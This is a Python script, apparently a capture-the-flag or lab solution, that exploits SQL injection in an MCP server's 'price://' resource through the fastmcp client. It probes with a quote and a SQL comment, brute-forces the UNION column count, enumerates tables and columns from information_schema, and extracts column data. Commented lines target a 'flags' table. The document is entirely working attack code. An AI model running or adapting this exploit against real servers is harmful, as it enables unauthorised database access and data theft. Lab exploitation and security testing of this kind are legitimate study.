import asyncio
from fastmcp import Client

# --- Configuration: adjust to your lab instance ---
SERVER_URL = "http://<SERVER_IP>:<PORT>/mcp/"

# The vulnerable resource scheme and a known-valid parameter value
RESOURCE_SCHEME = "price"       # e.g. "price" for price://{item}
VALID_ITEM = "banana"           # a value known to return a normal result

# Max columns to try when brute-forcing UNION SELECT column count
MAX_COLUMNS = 10

client = Client(SERVER_URL)


async def read(uri):
    try:
        result = await client.read_resource(uri)
        return result[0].text, None
    except Exception as e:
        return None, str(e)


def encode_payload(payload):
    """URL-encode spaces since URIs can't contain literal spaces or slashes."""
    return payload.replace(" ", "%20")


async def confirm_injection():
    print("=" * 60)
    print("STEP 1: Confirm baseline resource works")
    print("=" * 60)
    text, err = await read(f"{RESOURCE_SCHEME}://{VALID_ITEM}")
    print(f"[+] Baseline result: {text}" if text else f"[-] Baseline failed: {err}")

    print("\n" + "=" * 60)
    print("STEP 2: Probe with a single quote")
    print("=" * 60)
    text, err = await read(f"{RESOURCE_SCHEME}://{VALID_ITEM}'")
    print(f"[-] Error (expected): {err}" if err else f"[?] Unexpected success: {text}")

    print("\n" + "=" * 60)
    print("STEP 3: Confirm injection with a SQL comment")
    print("=" * 60)
    text, err = await read(f"{RESOURCE_SCHEME}://{VALID_ITEM}'--")
    if text:
        print(f"[!!!] Injection CONFIRMED — query still returns data: {text}")
        return True
    else:
        print(f"[-] Comment payload failed: {err}")
        return False


async def find_column_count():
    print("\n" + "=" * 60)
    print("STEP 4: Determine UNION column count")
    print("=" * 60)
    for n in range(1, MAX_COLUMNS + 1):
        columns = ",".join(str(i) for i in range(1, n + 1))
        payload = f"{RESOURCE_SCHEME}://x'{encode_payload(f' UNION SELECT {columns}--')}"
        text, err = await read(payload)
        if text:
            print(f"[!!!] Column count confirmed: {n} -> {text}")
            return n
        else:
            print(f"[-] {n} columns failed: {err}")
    print("[-] Could not determine column count up to MAX_COLUMNS. Increase MAX_COLUMNS.")
    return None


async def enumerate_tables(n_columns):
    print("\n" + "=" * 60)
    print("STEP 5: Enumerate tables via information_schema")
    print("=" * 60)
    # Put the useful data in column 1, pad the rest with NULL
    cols = ["table_name"] + ["NULL"] * (n_columns - 1)
    query = f" UNION SELECT {','.join(cols)} FROM information_schema.tables--"
    payload = f"{RESOURCE_SCHEME}://x'{encode_payload(query)}"
    text, err = await read(payload)
    print(f"[+] Tables: {text}" if text else f"[-] Failed: {err}")
    return text


async def enumerate_columns(n_columns, table_name):
    print("\n" + "=" * 60)
    print(f"STEP 6: Enumerate columns for table '{table_name}'")
    print("=" * 60)
    cols = ["column_name"] + ["NULL"] * (n_columns - 1)
    query = f" UNION SELECT {','.join(cols)} FROM information_schema.columns WHERE table_name='{table_name}'--"
    payload = f"{RESOURCE_SCHEME}://x'{encode_payload(query)}"
    text, err = await read(payload)
    print(f"[+] Columns: {text}" if text else f"[-] Failed: {err}")
    return text


async def extract_data(n_columns, column_name, table_name):
    print("\n" + "=" * 60)
    print(f"STEP 7: Extract '{column_name}' from '{table_name}'")
    print("=" * 60)
    cols = [column_name] + ["NULL"] * (n_columns - 1)
    query = f" UNION SELECT {','.join(cols)} FROM {table_name}--"
    payload = f"{RESOURCE_SCHEME}://x'{encode_payload(query)}"
    text, err = await read(payload)
    print(f"[!!!] Result: {text}" if text else f"[-] Failed: {err}")
    return text


async def main():
    async with client:
        if not await confirm_injection():
            print("\n[-] Injection not confirmed with default payloads. Adjust manually.")
            return

        n_columns = await find_column_count()
        if not n_columns:
            return

        await enumerate_tables(n_columns)

        # --- Manual step ---
        # Review the table list printed above, then set TABLE_NAME below
        # and re-run enumerate_columns / extract_data, or uncomment and
        # fill in directly here once you know the table/column names:
        #
        # TABLE_NAME = "flags"
        # await enumerate_columns(n_columns, TABLE_NAME)
        #
        # COLUMN_NAME = "flag"
        # await extract_data(n_columns, COLUMN_NAME, TABLE_NAME)


asyncio.run(main())
